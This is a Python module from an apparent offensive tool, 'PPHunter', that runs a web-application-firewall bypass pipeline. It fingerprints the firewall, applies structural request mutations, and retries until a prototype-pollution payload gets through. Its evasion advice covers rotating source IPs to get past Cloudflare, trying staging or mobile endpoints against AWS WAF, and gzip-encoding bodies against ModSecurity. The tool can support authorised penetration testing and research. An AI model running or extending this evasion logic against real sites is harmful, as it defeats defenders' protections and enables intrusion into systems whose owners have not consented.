"""PPHunter — WAF Bypass Engine — orchestrates the full bypass pipeline.

Ties together: fingerprinter + structural_mutator + bypass_selector + bypass_validator.

The WAFFLED approach (ACSAC 2025): mutate request structure, not payload content.
"""

from __future__ import annotations

import asyncio
from dataclasses import dataclass, field

import httpx

from pphunter.bypass_selector import BypassSelector
from pphunter.bypass_validator import BypassResult, BypassValidator, find_working_bypass
from pphunter.structural_mutator import MutatedRequest, StructuralMutator
from pphunter.waf_fingerprinter import WAFProfile, WAFFingerprinter


@dataclass
class WAFBypassResult:
    """Result of the full probe_and_bypass pipeline."""
    waf_profile: WAFProfile
    bypass_found: bool
    working_strategy: BypassResult | None
    all_attempts: list[BypassResult] = field(default_factory=list)
    payload_delivered: bool = False
    recommendation: str = ""


class WAFBypassEngine:
    """
    Full WAF bypass pipeline orchestrator.

    Pipeline:
    1. Fingerprint WAF and backend framework
    2. Generate all 12 structural mutations
    3. Rank by WAF profile
    4. Try top ranked strategies until one works
    5. Return working bypass or best effort
    """

    def __init__(
        self,
        rate_limiter=None,
    ):
        self.fingerprinter = WAFFingerprinter()
        self.mutator = StructuralMutator()
        self.selector = BypassSelector()
        self.validator = BypassValidator()
        self._rate_limiter = rate_limiter

    async def get_waf_profile(
        self,
        target: str,
        client: httpx.AsyncClient,
        rate_limiter,
    ) -> WAFProfile:
        """
        Public access to WAF fingerprinting for use by other modules.

        Args:
            target: Target URL
            client: httpx AsyncClient
            rate_limiter: Rate limiter

        Returns:
            WAFProfile with detected WAF vendor, framework, and content-type acceptance
        """
        return await self.fingerprinter.fingerprint(target, client, rate_limiter)

    async def probe_and_bypass(
        self,
        payload: dict,
        endpoint: str,
        method: str = "POST",
        existing_cookies: dict | None = None,
        client: httpx.AsyncClient | None = None,
        rate_limiter=None,
        max_attempts: int = 6,
    ) -> WAFBypassResult:
        """
        Full bypass pipeline: fingerprint → mutate → rank → validate.

        Args:
            payload: Attack payload dict (e.g. {"__proto__": {"key": "value"}})
            endpoint: Target URL
            method: HTTP method (default POST)
            existing_cookies: Existing cookies for phantom_version_cookie strategy
            client: httpx AsyncClient (created if not provided)
            rate_limiter: Rate limiter
            max_attempts: Maximum strategies to try (default 6)

        Returns:
            WAFBypassResult with working strategy or best-effort result
        """
        # Create client if not provided
        own_client = client is None
        if client is None:
            client = httpx.AsyncClient()

        try:
            # Step 1: Fingerprint
            profile = await self.fingerprinter.fingerprint(endpoint, client, rate_limiter)

            # Step 2: Generate all 12 mutations
            mutations = self.mutator.mutate(
                payload,
                endpoint,
                waf_profile=profile,
                existing_cookies=existing_cookies,
            )

            # Step 3: Rank by WAF profile
            ranked_mutations = self.selector.rank_strategies(profile, mutations)

            # Step 4: Try top strategies until one works
            working = await find_working_bypass(
                ranked_mutations,
                endpoint,
                profile,
                client,
                rate_limiter or self._rate_limiter,
                max_attempts=max_attempts,
            )

            if working:
                return WAFBypassResult(
                    waf_profile=profile,
                    bypass_found=True,
                    working_strategy=working,
                    payload_delivered=True,
                    recommendation=_build_recommendation(profile, working),
                )

            # All strategies blocked
            return WAFBypassResult(
                waf_profile=profile,
                bypass_found=False,
                working_strategy=None,
                recommendation=_build_blocked_recommendation(profile),
            )

        finally:
            if own_client:
                await client.aclose()

    async def send_with_bypass(
        self,
        payload: dict,
        endpoint: str,
        method: str = "POST",
        existing_cookies: dict | None = None,
        client: httpx.AsyncClient | None = None,
        rate_limiter=None,
    ) -> tuple[httpx.Response | None, MutatedRequest | None]:
        """
        Send a payload using the best available bypass strategy.

        Returns (response, mutation_used) or (None, None) if all blocked.

        This is a convenience method for SSPP detector integration.
        """
        result = await self.probe_and_bypass(
            payload=payload,
            endpoint=endpoint,
            method=method,
            existing_cookies=existing_cookies,
            client=client,
            rate_limiter=rate_limiter,
        )

        if result.bypass_found and result.working_strategy:
            own_client = client is None
            if client is None:
                client = httpx.AsyncClient()
            try:
                mutation = result.working_strategy.request_sent
                kwargs: dict[str, Any] = {
                    "url": endpoint,
                    "headers": dict(mutation.headers),
                    "timeout": 10.0,
                }
                req_method = getattr(client, method.lower())
                response = await req_method(**kwargs)
                return response, mutation
            finally:
                if own_client:
                    await client.aclose()

        return None, None


def _build_recommendation(profile: WAFProfile, working: BypassResult) -> str:
    """Build a human-readable recommendation string."""
    waf = profile.waf_vendor or "unknown WAF"
    framework = profile.backend_framework or "unknown framework"
    strategy = working.strategy_id
    category = working.request_sent.bypass_category

    return (
        f"Use '{strategy}' ({category}) against {waf} ({framework}). "
        f"Status {working.response_status}, evidence: {working.bypass_evidence}."
    )


def _build_blocked_recommendation(profile: WAFProfile) -> str:
    """Build recommendation when all strategies are blocked."""
    waf = profile.waf_vendor or "unknown WAF"

    recommendations_by_waf = {
        "cloudflare": "Cloudflare WAF is blocking all attempts. Consider using a different proxy/ASN to change your source IP, or try cookie-based delivery via phantom $Version cookie.",
        "aws_waf": "AWS WAF is blocking all attempts. Try submitting the same payload via a different entry point (mobile API, staging endpoint) if available.",
        "modsecurity": "ModSecurity is blocking. Try gzip body encoding (STRUCT-02) — ModSecurity often skips compressed body inspection.",
        "generic": "No WAF detected or generic blocking. Try reducing mutation frequency or changing payload delivery method.",
    }

    return recommendations_by_waf.get(
        waf,
        f"{waf} is blocking all bypass attempts. Consider manual testing with targeted encoding variations."
    )
